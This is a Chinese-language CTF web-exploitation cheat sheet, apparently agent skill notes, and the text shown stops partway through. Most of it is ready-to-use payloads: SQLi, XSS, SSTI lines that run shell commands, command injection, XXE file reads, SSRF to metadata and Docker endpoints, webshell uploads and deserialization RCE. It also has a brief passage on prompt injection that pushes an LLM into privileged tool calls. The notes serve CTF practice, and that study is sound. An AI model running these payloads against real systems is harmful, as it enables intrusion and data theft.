# CTF Web 实战笔记

从 `SKILL.md` 移出的长篇利用笔记，使主技能可以专注于路由和首轮执行。

## 目录

- [信息收集](#reconnaissance)
- [SQL 注入速查](#sql-injection-quick-reference)
- [XSS 速查](#xss-quick-reference)
- [通过 JSONP 回调外带的 XSSI](#xssi-via-jsonp-callback-exfiltration)
- [路径遍历 / LFI 速查](#path-traversal--lfi-quick-reference)
- [JWT 速查](#jwt-quick-reference)
- [SSTI 速查](#ssti-quick-reference)
- [Python str.format() 属性遍历 (PlaidCTF 2017)](#python-strformat-attribute-traversal-plaidctf-2017)
- [SSRF 速查](#ssrf-quick-reference)
- [命令注入速查](#command-injection-quick-reference)
- [XXE 速查](#xxe-quick-reference)
- [PHP 类型混淆速查](#php-type-juggling-quick-reference)
- [PHP 文件包含 / LFI 速查](#php-file-inclusion--lfi-quick-reference)
- [代码注入速查](#code-injection-quick-reference)
- [Java 反序列化](#java-deserialization)
- [Python Pickle 反序列化](#python-pickle-deserialization)
- [条件竞争（检查时与使用时，TOCTOU）](#race-conditions-time-of-check-to-time-of-use)
- [Node.js 速查](#nodejs-quick-reference)
- [认证与访问控制速查](#auth--access-control-quick-reference)
- [Apache CVE-2012-0053 HttpOnly Cookie 泄露](#apache-cve-2012-0053-httponly-cookie-leak)
- [Apache mod_status 信息泄露](#apache-mod_status-information-disclosure)
- [开放重定向利用链](#open-redirect-chains)
- [现代 Web CTF 模式 (2025/2026)](#modern-web-ctf-patterns-20252026)
- [子域名接管](#subdomain-takeover)
- [文件上传到 RCE](#file-upload-to-rce)
- [多阶段利用链模式](#multi-stage-chain-patterns)
- [Flask/Werkzeug 调试模式](#flaskwerkzeug-debug-mode)
- [利用外部 DTD 绕过过滤的 XXE](#xxe-with-external-dtd-filter-bypass)
- [JSFuck 解码](#jsfuck-decoding)
- [通过 jQuery Hashchange 的 DOM XSS (Crypto-Cat)](#dom-xss-via-jquery-hashchange-crypto-cat)
- [Shadow DOM XSS](#shadow-dom-xss)
- [DOM Clobbering + MIME 不匹配](#dom-clobbering--mime-mismatch)
- [通过缓存代理的 HTTP 请求走私](#http-request-smuggling-via-cache-proxy)
- [路径遍历：URL 编码斜杠绕过](#path-traversal-url-encoded-slash-bypass)
- [WeasyPrint SSRF 与文件读取 (CVE-2024-28184)](#weasyprint-ssrf--file-read-cve-2024-28184)
- [MongoDB 正则 / $where 盲注](#mongodb-regex--where-blind-injection)
- [Pongo2 / Go 模板注入](#pongo2--go-template-injection)
- [上传含 PHP Webshell 的 ZIP](#zip-upload-with-php-webshell)
- [针对隐藏文件的 basename() 绕过](#basename-bypass-for-hidden-files)
- [自定义线性 MAC 伪造](#custom-linear-mac-forgery)
- [CSS/JS 付费墙绕过](#cssjs-paywall-bypass)
- [SSRF 到 Docker API 的 RCE 利用链](#ssrf-to-docker-api-rce-chain)
- [通过 xsi:type 的 Castor XML 反序列化 (Atlas HTB)](#castor-xml-deserialization-via-xsitype-atlas-htb)
- [Apache ErrorDocument 表达式文件读取 (Zero HTB)](#apache-errordocument-expression-file-read-zero-htb)
- [HTTP TRACE 方法绕过](#http-trace-method-bypass)
- [LLM/AI 聊天机器人越狱](#llmai-chatbot-jailbreak)
- [管理机器人 javascript: URL Scheme 绕过](#admin-bot-javascript-url-scheme-bypass)
- [通过图片加载时序的 XS-Leak + GraphQL CSRF (HTB GrandMonty)](#xs-leak-via-image-load-timing--graphql-csrf-htb-grandmonty)
- [React Server Components Flight 协议 RCE (Ehax 2026)](#react-server-components-flight-protocol-rce-ehax-2026)
- [Unicode 大小写折叠 XSS 绕过 (UNbreakable 2026)](#unicode-case-folding-xss-bypass-unbreakable-2026)
- [CSS 字体字形 + 容器查询数据外带 (UNbreakable 2026)](#css-font-glyph--container-query-data-exfiltration-unbreakable-2026)
- [Hyperscript / Alpine.js CDN CSP 绕过 (UNbreakable 2026)](#hyperscript--alpinejs-cdn-csp-bypass-unbreakable-2026)
- [Solidity 瞬态存储清除碰撞 (0.8.28-0.8.33)](#solidity-transient-storage-clearing-collision-0828-0833)
- [Chrome Unicode URL 规范化绕过 (RCTF 2017)](#chrome-unicode-url-normalization-bypass-rctf-2017)
- [通过 base 标签劫持的 CSP Nonce 绕过 (BSidesSF 2026)](#csp-nonce-bypass-via-base-tag-hijacking-bsidessf-2026)
- [JA4/JA4H TLS 指纹匹配 (BSidesSF 2026)](#ja4ja4h-tls-fingerprint-matching-bsidessf-2026)
- [通过泄露的 JS 密钥实现客户端 HMAC 绕过 (Codegate 2013)](#client-side-hmac-bypass-via-leaked-js-secret-codegate-2013)
- [SQLi 关键字分片绕过 (SecuInside 2013)](#sqli-keyword-fragmentation-bypass-secuinside-2013)
- [通过剥离 STOP 操作码实现 Pickle 链式执行 (VolgaCTF 2013)](#pickle-chaining-via-stop-opcode-stripping-volgactf-2013)
- [XPath 盲注 (BaltCTF 2013)](#xpath-blind-injection-baltctf-2013)
- [利用 SQLite 文件路径遍历绕过字符串相等判断 (Codegate 2013)](#sqlite-file-path-traversal-to-bypass-string-equality-codegate-2013)
- [通过过滤词扩展操纵 PHP 序列化长度 (0CTF 2016)](#php-serialization-length-manipulation-via-filter-word-expansion-0ctf-2016)
- [通过 link prefetch 绕过 CSP (Boston Key Party 2016)](#csp-bypass-via-link-prefetch-boston-key-party-2016)
- [通过 X-Forwarded-For 请求头的 XML 注入 (Pwn2Win 2016)](#xml-injection-via-x-forwarded-for-header-pwn2win-2016)
- [利用 Base64 解码宽容性与参数覆盖绕过签名 (BCTF 2016)](#base64-decode-leniency-and-parameter-override-for-signature-bypass-bctf-2016)
- [常见 Flag 位置](#common-flag-locations)

## 信息收集

- 查看源码中的 HTML 注释，检查 JS/CSS 文件中的内部 API
- 寻找 `.map` source map 文件
- 检查响应头中的自定义 X- 开头请求头和认证线索
- 常见路径：`/robots.txt`, `/sitemap.xml`, `/.well-known/`, `/admin`, `/api`, `/debug`, `/.git/`, `/.env`
- 在 JS 打包文件中搜索隐藏端点：`grep -oE '"/api/[^"]+"'`
- 检查是否存在可绕过的客户端校验
- 对比 UI 发送的内容与 API 接受的内容（阅读 JS 打包文件获取所有字段）
- 检查返回 404 的静态资源 — `favicon.ico`, `robots.txt` 尽管状态码报错，仍可能包含数据：`strings favicon.ico | grep -i flag`
- Tor 隐藏服务：`feroxbuster -u 'http://target.onion/' -w wordlist.txt --proxy socks5h://127.0.0.1:9050 -t 10 -x .txt,.html,.bak`

## SQL 注入速查

**检测：** 发送 `'` — 语法错误表明存在 SQLi

```sql
' OR '1'='1                    # Classic auth bypass
' OR 1=1--                     # Comment termination
username=\&password= OR 1=1--  # Backslash escape quote bypass
' UNION SELECT sql,2,3 FROM sqlite_master--  # SQLite schema
0x6d656f77                     # Hex encoding for 'meow' (bypass quotes)
```

WAF 绕过：XML 实体编码（`&#x55;NION`）、EXIF 元数据注入（`exiftool -Comment="' UNION SELECT..."`）、Shift-JIS `\u00a5`→`0x5c` 反斜杠、二维码 payload 注入、双关键字嵌套（`selselectect`）。所有技术见 [sql-injection.md](sql-injection.md)。

MySQL 会话变量双值注入：`@var:=` 赋值在同一连接的连续查询中会返回不同值。PHP PCRE 回溯上限 WAF 绕过：1M+ 字符会导致 `preg_match()` 返回 `false`，从而通过 `!false` 判断。`information_schema.processlist` 条件竞争可从并发查询中泄露机密。见 [sql-injection.md](sql-injection.md)。

PHP preg_replace /e RCE 和 Prolog 注入见 [server-side-exec.md](server-side-exec.md)。通过 DNS 记录的 SQLi 和 SQLi 关键字分片见 [server-side-exec-2.md](server-side-exec-2.md)。

## XSS 速查

```html
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
```

过滤器绕过：十六进制 `\x3cscript\x3e`、实体 `&#60;script&#62;`、大小写混合 `<ScRiPt>`、事件处理器。
- **XSS 点号过滤绕过：** 十进制 IP（`1551576387` = `92.123.45.67`）可消除 URL 中的点号。JavaScript 方括号写法（`document["cookie"]`）可替代点号属性访问。见 [client-side-advanced.md](client-side-advanced.md#xss-dot-filter-bypass-via-decimal-ip-and-bracket-notation-33c3-ctf-2016)。
- **跨源 Cookie XSS：** 从一个子域设置 `domain=.parent.tld` 的 cookie，以注入会在兄弟子域渲染的 XSS payload。见 [client-side-advanced.md](client-side-advanced.md#cross-origin-xss-via-shared-parent-domain-cookie-injection-0ctf-2017)。
- **AngularJS 1.x 沙箱逃逸：** 覆盖 `String.prototype.charAt` 为 `trim` 以绕过 AngularJS 表达式沙箱，然后用 `$eval` 执行任意 JS。见 [client-side.md](client-side.md#angularjs-1x-sandbox-escape-via-charattrim-override-google-ctf-2017)。

DOMPurify 绕过、缓存投毒、CSPT、React 输入技巧见 [client-side.md](client-side.md)。

## 通过 JSONP 回调外带的 XSSI

JSONP 端点（`?callback=func`）会把敏感数据包装进函数调用。通过 `<script src>` 加载跨源资源并指定自定义回调即可外带。利用链：SHA1 cookie 反推 -> 调试端点上的 IDOR -> XSSI -> 云函数 OOB。见 [client-side-advanced.md](client-side-advanced.md#xssi-via-jsonp-callback-with-cloud-function-exfiltration-bsidessf-2026)。

## 路径遍历 / LFI 速查

```text
../../../etc/passwd
....//....//....//etc/passwd     # Filter bypass
..%2f..%2f..%2fetc/passwd        # URL encoding
%252e%252e%252f                  # Double URL encoding
{.}{.}/flag.txt                  # Brace stripping bypass
```

**Windows 8.3 短文件名绕过：** `FILEFO~1.EXT` 短名可绕过检查长文件名的路径过滤器。见 [server-side-advanced-2.md](server-side-advanced-2.md#windows-83-short-filename-path-traversal-bypass-tokyo-westerns-2016)。

**URL parse_url @ 绕过：** `http://valid@attacker.com/` -- PHP `parse_url()` 会将 `attacker.com` 提取为 host，从而绕过域名检查。见 [server-side-advanced-2.md](server-side-advanced-2.md#url-parse_url--symbol-bypass-ekoparty-ctf-2016)。
- **SSRF 双 @ 解析差异：** `http://x:x@127.0.0.1:80@allowed.host/path` — `parse_url()` 看到的是 `allowed.host`，curl 却连接到 `127.0.0.1`。与单 @ 绕过不同。见 [server-side-advanced-2.md](server-side-advanced-2.md#ssrf-via-parse_urlcurl-url-parsing-discrepancy-33c3-ctf-2016)。

**/dev/fd 符号链接绕过：** 当 `/proc` 被列入黑名单时，使用 `/dev/fd/../environ` -- `/dev/fd` 符号链接到 `/proc/self/fd`，因此 `../` 可到达 `/proc/self/`。见 [server-side-advanced.md](server-side-advanced.md#devfd-symlink-to-bypass-proc-filter-google-ctf-2017)。

**Python 陷阱：** `os.path.join('/app/public', '/etc/passwd')` 会返回 `/etc/passwd`

## JWT 速查

1. `alg: none` — 完全移除签名
2. 算法混淆（RS256→HS256）— 用公钥签名
3. 弱密钥 — 使用 hashcat/flask-unsign 爆破
4. 密钥暴露 — 检查 `/api/getPublicKey`, `.env`, `/debug/config`
5. 余额重放 — 保存 JWT，消费，再重放旧 JWT，退回物品获利
6. 未校验签名 — 修改 payload，保留原始签名
7. JWK 请求头注入 — 在 token 头中嵌入攻击者公钥
8. JKU 请求头注入 — 指向攻击者控制的 JWKS URL
9. KID 路径遍历 — 使用 `../../../dev/null` 得到空密钥，或在 KID 中进行 SQL 注入

完整的 JWT/JWE 攻击与会话操纵见 [auth-jwt.md](auth-jwt.md)。

## SSTI 速查

**检测：** `{{7*7}}` 返回 `49`

```python
# Jinja2 RCE
{{self.__init__.__globals__.__builtins__.__import__('os').popen('id').read()}}
# Go template
{{.ReadFile "/flag.txt"}}
# EJS
<%- global.process.mainModule.require('child_process').execSync('id') %>
# Jinja2 quote bypass (keyword args):
{{obj.__dict__.update(attr=value) or obj.name}}
```

**Mako SSTI（Python）：** `${__import__('os').popen('id').read()}` — 无沙箱，`${}` 或 `<% %>` 内就是普通 Python。**Twig SSTI（PHP）：** `{{['id']|map('system')|join}}` — 可通过 `{{7*'7'}}` 与 Jinja2 区分（Twig 会重复字符串，Jinja2 返回 49）。见 [server-side.md](server-side.md#mako-ssti) 和 [server-side.md](server-side.md#twig-ssti)。

**引号过滤绕过：** 使用 `__dict__.update(key=value)` — 关键字参数无需引号。见 [server-side.md](server-side.md#ssti-quote-filter-bypass-via-__dict__update-apoorvctf-2026)。

**ERB SSTI（Ruby/Sinatra）：** `<%= Sequel::DATABASES.first[:table].all %>` 通过全局 `Sequel::DATABASES` 数组绕过 ERBSandbox 的变量名限制。见 [server-side.md](server-side.md#erb-ssti--sequeldatabases-bypass-bearcatctf-2026)。

## Python str.format() 属性遍历 (PlaidCTF 2017)

Python `str.format()` 允许点号属性遍历（`{0.attr.subattr}`）和方括号索引（`{0[key]}`）。当用户输入进入 `.format(obj)` 时，无需模板引擎即可泄露任意属性。区别于 SSTI。见 [server-side.md](server-side.md#python-strformat-attribute-traversal-plaidctf-2017)。

**Thymeleaf SpEL SSTI（Java/Spring）：** `${T(org.springframework.util.FileCopyUtils).copyToByteArray(new java.io.File("/flag.txt"))}` 可在标准 I/O 被 WAF 拦截时通过 Spring 工具类读取文件。在 distroless 容器（无 shell）中也能工作。见 [server-side-exec.md](server-side-exec.md#thymeleaf-spel-ssti--spring-filecopyutils-waf-bypass-apoorvctf-2026)。

## SSRF 速查

```text
127.0.0.1, localhost, 127.1, 0.0.0.0, [::1]
127.0.0.1.nip.io, 2130706433, 0x7f000001
```

用于 TOCTOU 的 DNS rebinding：https://lock.cmpxchg8b.com/rebinder.html

**Host 请求头 SSRF：** 服务端根据 `Host` 请求头构造内部请求 URL（例如 `http.Get("http://" + request.Host + "/validate")`）。将 Host 设为攻击者域名 → 校验请求会发往攻击者服务器。见 [server-side.md](server-side.md#host-header-ssrf-mireactf)。

**通过 SSRF 的 ElasticSearch Groovy RCE：** SSRF 访问 9200 端口的内部 ES，可通过 `script_fields` Groovy 脚本实现 RCE（5.0 之前）。见 [server-side-advanced-2.md](server-side-advanced-2.md#elasticsearch-groovy-script_fields-rce-via-ssrf-volgactf-2017)。

## 命令注入速查

```bash
; id          | id          `id`          $(id)
%0aid         # Newline     127.0.0.1%0acat /flag
```

当 cat/head 被拦截时：`sed -n p flag.txt`, `awk '{print}'`, `tac flag.txt`

**Bash 花括号展开（无空格注入）：** `{ls,-la,..}` 会展开为 `ls -la ..`，无需字面空格。见 [server-side-exec-2.md](server-side-exec-2.md#bash-brace-expansion-for-space-free-command-injection-insomnihack-2016)。

**Git CLI 换行符注入：** URL 路径中的 `%0a` 可跳出只过滤 `;|&<>` 的反引号/system() shell 调用。见 [server-side.md](server-side-2.md#git-cli-newline-injection-via-url-path-bsidessf-2026)。

## XXE 速查

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root>&xxe;</root>
```

PHP 过滤器：`<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/flag.txt">`

**DOCX 上传中的 XXE：** DOCX 即 ZIP+XML；在压缩包内的 `[Content_Types].xml` 中注入 XXE。见 [server-side.md](server-side-2.md#xxe-via-docxoffice-xml-upload-school-ctf-2016)。

## PHP 类型混淆速查

宽松的 `==` 会执行类型转换：`0 == "string"` 为 `true`，`"0e123" == "0e456"` 为 `true`（魔法哈希）。发送 JSON 整数 `0` 可绕过字符串密码检查。`strcmp([], "str")` 返回 `NULL`，可通过 `!strcmp()`。防御应使用 `===`。

对比表和利用 payload 见 [server-side.md](server-side.md#php-type-juggling)。

## PHP 文件包含 / LFI 速查

`php://filter/convert.base64-encode/resource=config` 可泄露 PHP 源码而不执行。常见 LFI 目标：`/etc/passwd`, `/proc/self/environ`, 应用配置文件。在 PHP < 5.3.4 上，空字节（`%00`）可截断 `.php` 后缀。

过滤器链和 RCE 技术见 [server-side.md](server-side.md#php-file-inclusion--phpfilter)。

## 代码注入速查

**Ruby `instance_eval`：** 闭合字符串 + 注释：`VALID');INJECTED_CODE#`
**Perl `open()`：** 2 参数 open 允许管道：`|command|`
**JS `eval` 黑名单绕过：** `row['con'+'structor']['con'+'structor']('return this')()`
**PHP 反序列化：** 在 cookie 中构造序列化对象 → LFI/RCE
**LaTeX 注入：** `\input{|"cat /flag.txt"}` — 在 PDF 生成服务中通过管道语法执行 shell 命令。无 shell 时可用 `\@@input"/etc/passwd"` 读取文件。
- **LaTeX 受限 write18 绕过：** 当 `write18` 受限时，`mpost -ini "-tex=bash -c (cmd)" file.mp` 利用 mpost 的白名单身份执行任意命令。`${IFS}` 可替代空格。见 [server-side-advanced-2.md](server-side-advanced-2.md#latex-rce-via-mpost-restricted-write18-bypass-33c3-ctf-2016)。

**PHP 反引号 eval（字符数限制）：** `` echo`cat *`; `` -- PHP 反引号 = `shell_exec()`，最短仅 8 个字符即可完成 RCE。使用 `` `$_GET[0]`; `` 可将 payload 移至 URL 参数。见 [server-side-exec.md](server-side-exec.md#php-backtick-eval-under-character-limit-easyctf-2017)。
**PHP assert() 注入：** `assert("strpos('$input', '..') === false")` — 注入 `') || system('cmd');//` 实现 RCE（PHP < 7.2）。见 [server-side-exec.md](server-side-exec.md#php-assert-string-evaluation-injection-csaw-ctf-2016)。
**Common Lisp `read` 注入：** `#.(run-shell-command "cat /flag")` — reader macro 在解析时求值。见 [server-side-exec-2.md](server-side-exec-2.md#common-lisp-injection-via-reader-macro-insomnihack-2016)。
**Ruby ObjectSpace 扫描：** `ObjectSpace.each_object(String)` 会导出内存中的所有字符串，包括 flag。见 [server-side-exec.md](server-side-exec.md#ruby-objectspace-memory-scanning-for-flag-extraction-tokyo-westerns-2016)。

完整 payload 和绕过技术见 [server-side-exec.md](server-side-exec.md)。

## Java 反序列化

序列化的 Java 对象（`rO0AB` / `aced0005`）+ ysoserial gadget 链 → 通过 `ObjectInputStream.readObject()` 实现 RCE。盲检测可尝试 `CommonsCollections1-7`、`URLDNS`。见 [server-side-deser.md](server-side-deser.md#java-deserialization-ysoserial)。

## Python Pickle 反序列化

`pickle.loads()` 调用 `__reduce__()` → `(os.system, ('cmd',))` 立即 RCE。也可通过 `yaml.load()`、`torch.load()`、`joblib.load()` 触发。见 [server-side-deser.md](server-side-deser.md#python-pickle-deserialization)。

## 条件竞争（检查时与使用时，TOCTOU）

并发请求可绕过“先检查后执行”模式（余额、优惠券、注册）。同时发送 50 个请求 — 全部看到修改前的状态。见 [server-side-deser.md](server-side-deser.md#race-conditions-time-of-check-to-time-of-use)。

## Node.js 速查

**原型链污染：** `{"__proto__": {"isAdmin": true}}` 或 flatnest 循环引用绕过
**VM 逃逸：** `this.constructor.constructor("return process")()` → RCE
**完整利用链：** 污染 → 在 Happy-DOM 中启用 JS eval → VM 逃逸 → RCE

**原型链污染权限绕过：** 在 JSON 端点上发送 `{"__proto__":{"isAdmin":true}}` 会污染 `Object.prototype`。即使漏洞看起来是别的问题，也始终尝试 `__proto__` 注入。

详细利用见 [node-and-prototype.md](node-and-prototype.md)。

## 认证与访问控制速查

- Cookie 操纵：`role=admin`, `isAdmin=true`
- 公开管理登录 Cookie 预置：检查 `/admin/login` 是否设置可复用的管理员会话 cookie
- Host 请求头绕过：`Host: 127.0.0.1`
- 隐藏端点：在 JS 打包文件中搜索 `/api/internal/`, `/api/admin/`；使用认证 cookie fuzz 非 `/api` 路由，如 `/internal/*`
- 客户端关卡：`window.overrideAccess = true` 或直接调用 API
- 密码推断：个人资料数据 + 结构化 ID 格式 → 爆破
- 弱签名：检查是否只校验哈希的前 N 个字符
- 仿射密码 OTP：仅 312 种可能值（`12 mults × 26 adds`），几秒内即可全部爆破
- TOTP srand(time()) 弱点：同步服务器时钟以预测验证码。见 [auth-and-access.md](auth-and-access.md#totp-recovery-via-php-srandtime-seed-weakness-tum-ctf-2016)
- Express.js `%2F` 中间件绕过、WIP 端点的 IDOR、git 历史凭据泄露
- CI/CD 变量窃取、身份提供商 API 接管（绕过 MFA：`not_configured_action: skip`）
- SAML SSO 自动化、Guacamole 参数提取、登录页投毒、TeamCity REST API RCE

## 现代 Web CTF 模式 (2025/2026)

这些是近期 CTF 中不断出现的现代 Web 模式，如果只依赖旧笔记很容易错过。

### OAuth/OIDC 邮箱规范化与子地址

常见错误：应用将 `alice+debug@example.com` 视为不同的登录身份，但下游身份提供商或数据库在规范化后将其视为同一账户。

**排查要点：**
- `email` 是否用 `lower()`, `trim()`, 或 `replace("+", "")` 进行比较
- 忽略 `preferred_username`, `sub`, 或 `oid` 的流程
- 特定于提供商的规范化，例如 Gmail 风格的加号别名

**快速测试：**
```bash
alice@example.com
alice+ctf@example.com
ALICE+ctf@example.com
alice%2Bctf@example.com
```

**利用模式：** 创建第二个别名，触发密码重置或登录，然后验证应用是否按原始邮箱字符串而非不可变的 subject claim 进行认证。

**检查：** 对比 `email`, `sub`, `oid`, `preferred_username`, 以及 `azp`/`aud` claim；验证服务端是否同时记录原始值和规范化后的值。

### WebAuthn challenge 固定与重放

现代应用常常校验 `challenge` 是否存在，但从不将其绑定到当前会话、origin 或注册请求。

**模式：** 服务端在会话中存储 challenge，随后只要加密签名有效，就接受此前在另一流程中观察到的 challenge。前端也可能允许在 `navigator.credentials.get()` 之后交换 cookie/会话。

**检查项：**
- `rpId` 和 `origin` 必须与当前页面匹配
- challenge 应绑定 nonce 且仅可使用一次
- 不应跨会话接受 `userHandle` 或 `allowCredentials`

### 通过 `window.open`、`postMessage` 与 `opener` 造成浏览器源混淆

近期 CTF 常利用那些信任子窗口却未执行严格 origin 检查的应用。

```javascript
const w = window.open('/oauth', '_blank');
window.addEventListener('message', e => {
  if (e.data.token) localStorage.setItem('token', e.data.token);
});
```

**模式：** 如果应用接受 `e.data` 却未校验 `event.origin` 和 `event.source`，恶意弹窗可以伪造 token 并写入 local/session storage。适当时使用 `noopener`, `noreferrer`, 和 `opener = null`。

**检查清单：** 验证 `event.origin === expectedOrigin`，将加密 nonce/challenge 绑定到具体流程，并优先使用 PKCE 而不是 URL hash 中的原始 token 片段。

### LLM / AI 工具调用提示词注入

危险的情况不只是模型被诱导打印机密文本，更在于模型被允许在错误的上下文中调用特权工具。

**危险信号：**
- 工具选择为 `auto` 且没有策略门控
- 工具描述暴露机密或内部元数据
- 不可信文档未经消毒即被插入模型上下文

**缓解措施：** 在策略层校验工具调用，要求参数在白名单内，并对敏感操作强制要求用户显式确认。

### 主机名规范化导致的 SSRF 解析器混淆

经典 SSRF 依然有效，但许多现代工具栈在 authority 或 host 规范化上存在分歧。

```text
http://localhost@127.0.0.1
http://127.0.0.1.nip.io
http://127.0.0.1.xip.io
http://0
http://0x7f.0.0.1
http://[::1]
http://localhost.localdomain
```

**为什么重要：** `urllib.parse`, `curl`, Node 的 `URL`, 以及后端框架可能对 host 是 `localhost`, `127.0.0.1`, 还是回环别名存在不同判断。WAF 通常会拦截明显的 IP，却放行解析到本地服务的主机名。

### GraphQL 别名与嵌套查询混淆

GraphQL 并非魔法：漏洞通常来自别名冲突、嵌套查询合并，或构造变更操作后缺少认证绑定。

**危险信号：**
- `alias` 名称与现有字段冲突
- 批量查询共享一个认证上下文，但不共享同一策略范围
- 自定义指令或动态字段混入同一 payload

**快速验证：** 使用 `alias` 和嵌套字段将同一对象以不同名称重复，观察单次请求是否让应用返回超出预期的数据。

### OAuth/OIDC `redirect_uri` 与 `state` 复用

近期许多 SSO 挑战本质上是回调混淆漏洞。

**典型问题：** `state` 或 `nonce` 虽然存在，但未绑定到特定的 `client_id`、浏览器会话或 `redirect_uri`；后端会跨不同租户或子域接受回调。

**检查清单：** 对 `client_id`, `redirect_uri`, `state`, 和 `nonce` 执行精确匹配校验；拒绝复用的 state 值；强制精确的 host/path 检查，而非后缀/前缀检查。

### WebSocket 与 SSE 认证混淆

应用有时在握手时校验认证，却从不针对每条消息重新检查会话。

**模式：** 角色变更或登出后，WS/SSE 流仍然接受旧 token 或未校验的事件 payload。使用 `curl -N` 和原始 socket 客户端验证服务端是否会在整条流上重新校验会话状态。

### Cookie 边界问题：SameSite、分区与跨子域泄露

许多 Web 挑战将基本的信任边界漏洞隐藏在 cookie 策略细节背后。

**检查项：**
- `Set-Cookie` 缺少 `SameSite`，或使用了过宽的 `Domain=`
- 兄弟子域意外共享认证 cookie
- 父域上用户可控的页面读取本应属于另一应用的 cookie

### 通过 ETag、Range 与 `Vary` 的缓存投毒

缓存层常常是隐藏的信任边界。

**模式：** 响应随请求头变化，但服务端未将其纳入 `Vary`；构造的 `If-None-Match` 或部分 `Range` 请求之后返回了过期的缓存响应；CDN 对 `Host` 或 `X-Forwarded-Host` 的剥离或改写不一致。

### Blob / File / data: URL 外带与渲染器混淆

浏览器可以从 `blob:`, `data:`, 和 `file:` URL 拉取活动内容，许多应用错误地信任了这些上下文。

**检查清单：** 检查 iframe、worker 和嵌套窗口中的 `blob:` 与 `data:` 流程；寻找 `URL.createObjectURL` 流程或未执行严格 `origin`/`source` 检查的同源处理器；验证用户可控的 MIME 类型是否会把文本变成活动脚本。

### 通过 localhost 与元数据端点进行 SSRF + 内部服务横向移动

现代 CTF 题目经常将 SSRF 与本地服务发现结合。

```text
http://169.254.169.254/
http://metadata.google.internal/
http://localhost:3000/
http://host.docker.internal/
http://127.0.0.1:2375/
http://127.0.0.1:9200/
http://127.0.0.1:6379/
```

**为什么重要：** 许多挑战应用在回环接口上暴露内部管理服务或调试端口；元数据端点常常泄露实例元数据或利用的下一阶段信息。

### Next.js / React 边缘渲染与 RSC 信任边界错误

框架漏洞往往只是老问题的新包装：将用户可控的状态传入受信任的服务端渲染路径。

**迹象：** server components 或 flight 数据被序列化到客户端；请求头或 cookie 未经消毒即作为 props 使用；路由参数被反射进受信任的 HTML 或组件树。

**快速测试：** 检查 `RSC`/`Flight` 请求头、服务端渲染路由中的请求 cookie，以及应用是否信任服务端生成的自定义响应而不校验 origin 或认证策略。

### 多租户 SSO 下的开放重定向、登录投毒与回调混淆

并非每个认证漏洞都是 JWT 伪造。许多只是回调路径混淆。

**模式：** 登录页接受攻击者控制的重定向目标，然后使用重定向后的用户上下文解析已认证账户；或者应用只比较重定向 URL 的后缀/前缀，而不是完整的规范化值。

**检查清单：** 比较回调参数，而不只是重定向 URL；检查后端在信任之前是否将回调状态绑定到特定租户或用户；测试通配符子域和多租户主机名。

---

## Apache CVE-2012-0053 HttpOnly Cookie 泄露

发送超大的 `Cookie` 请求头触发 400 Bad Request；Apache 的错误页面会反射 cookie 值，从而泄露 HttpOnly cookie。见 [cves.md](cves.md#cve-2012-0053-apache-httponly-cookie-leak-via-400-bad-request-rc3-ctf-2016)。

## Apache mod_status 信息泄露

`/server-status` 端点会暴露活跃 URL、客户端 IP 和会话数据。可用于发现管理端点和伪造会话。见 [auth-and-access.md](auth-and-access.md#apache-mod_status-information-disclosure--session-forging-29c3-ctf-2012)。

## 开放重定向链

将开放重定向（`?redirect=`, `?next=`, `?url=`）与 OAuth 流程串联以窃取 token。可用 `@`, `%00`, `//`, `\`, CRLF 绕过校验。见 [auth-and-access.md](auth-and-access.md#open-redirect-chains)。

## 子域名接管

悬空 CNAME → 在外部服务（GitHub Pages、S3、Heroku）上认领资源。使用 `subfinder` + `httpx` 枚举并检查指纹。见 [auth-and-access.md](auth-and-access.md#subdomain-takeover)。

访问控制绕过见 [auth-and-access.md](auth-and-access.md)，JWT/JWE 攻击见 [auth-jwt.md](auth-jwt.md)，OAuth/SAML/CI-CD/基础设施认证见 [auth-infra.md](auth-infra.md)。

## 文件上传到 RCE

- `.htaccess` 上传：`AddType application/x-httpd-php .lol` + webshell
- Gogs 符号链接：覆盖 `.git/config`，写入 `core.sshCommand` 实现 RCE
- Python `.so` 劫持：写入恶意共享库 + 删除 `.pyc` 强制重新导入
- ZipSlip：zip 内符号链接用于文件读取，路径遍历用于文件写入
- 日志投毒：在 User-Agent 中放置 PHP payload + 路径遍历包含日志
- PNG/PHP polyglot + 双扩展名：在 IEND chunk 之后包含 `<?php` 的合法 PNG，上传为 `.png.php`；当 `disable_functions` 拦截 exec 时，使用 `scandir('/')` + `file_get_contents()` 获取 flag。见 [server-side-exec-2.md](server-side-exec-2.md#pngphp-polyglot-upload--double-extension--disable_functions-bypass-metactf-flash-2026)。

详细步骤见 [server-side-exec.md](server-side-exec.md) 和 [server-side-exec-2.md](server-side-exec-2.md)。

## 多阶段利用链模式

**0xClinic 利用链：** 密码推断 → 路径遍历 + ReDoS oracle（从 `/proc/1/environ` 泄露机密）→ CRLF 注入（CSP 绕过 + 缓存投毒 + XSS）→ urllib scheme 绕过（SSRF）→ 通过路径遍历写入 `.so` → RCE

**链式利用关键要点：**
- 路径遍历 + 任意文件读取原语 → 泄露 `/proc/*/environ`, `/proc/*/cmdline`
- 请求头中的 CRLF → 一次达成 CSP 绕过 + 缓存投毒 + XSS
- Python 中的任意文件写入 → `.so` 劫持或覆盖 `.pyc` 实现 RCE
- 响应体被转为小写 → 使用十六进制转义（`\x3c` 表示 `<`）

## Flask/Werkzeug 调试模式

弱 session secret 爆破 + 伪造管理员会话 + Werkzeug 调试器 PIN RCE。完整攻击链见 [server-side-advanced.md](server-side-advanced.md#flaskwerkzeug-debug-mode-exploitation)。

## 利用外部 DTD 绕过过滤的 XXE

将恶意 DTD 托管在外部以绕过上传关键字过滤。payload 和 webhook.site 配置见 [server-side-advanced.md](server-side-advanced.md#xxe-with-external-dtd-filter-bypass)。

## JSFuck 解码

去掉末尾的 `()()`，在 Node.js 中 eval，`.toString()` 即可还原原始代码。见 [client-side.md](client-side.md#jsfuck-decoding)。

## 通过 jQuery Hashchange 的 DOM XSS (Crypto-Cat)

`$(location.hash)` + `hashchange` 事件 → 通过 iframe 实现 XSS：`<iframe src="https://target/#" onload="this.src+='<img src=x onerror=print()>'">`。见 [client-side.md](client-side.md#dom-xss-via-jquery-hashchange-crypto-cat)。

## Shadow DOM XSS

代理 `attachShadow` 以捕获 closed root；用 `(0,eval)` 逃逸作用域；`</script>` 注入。见 [client-side.md](client-side.md#shadow-dom-xss)。

## DOM Clobbering + MIME 不匹配

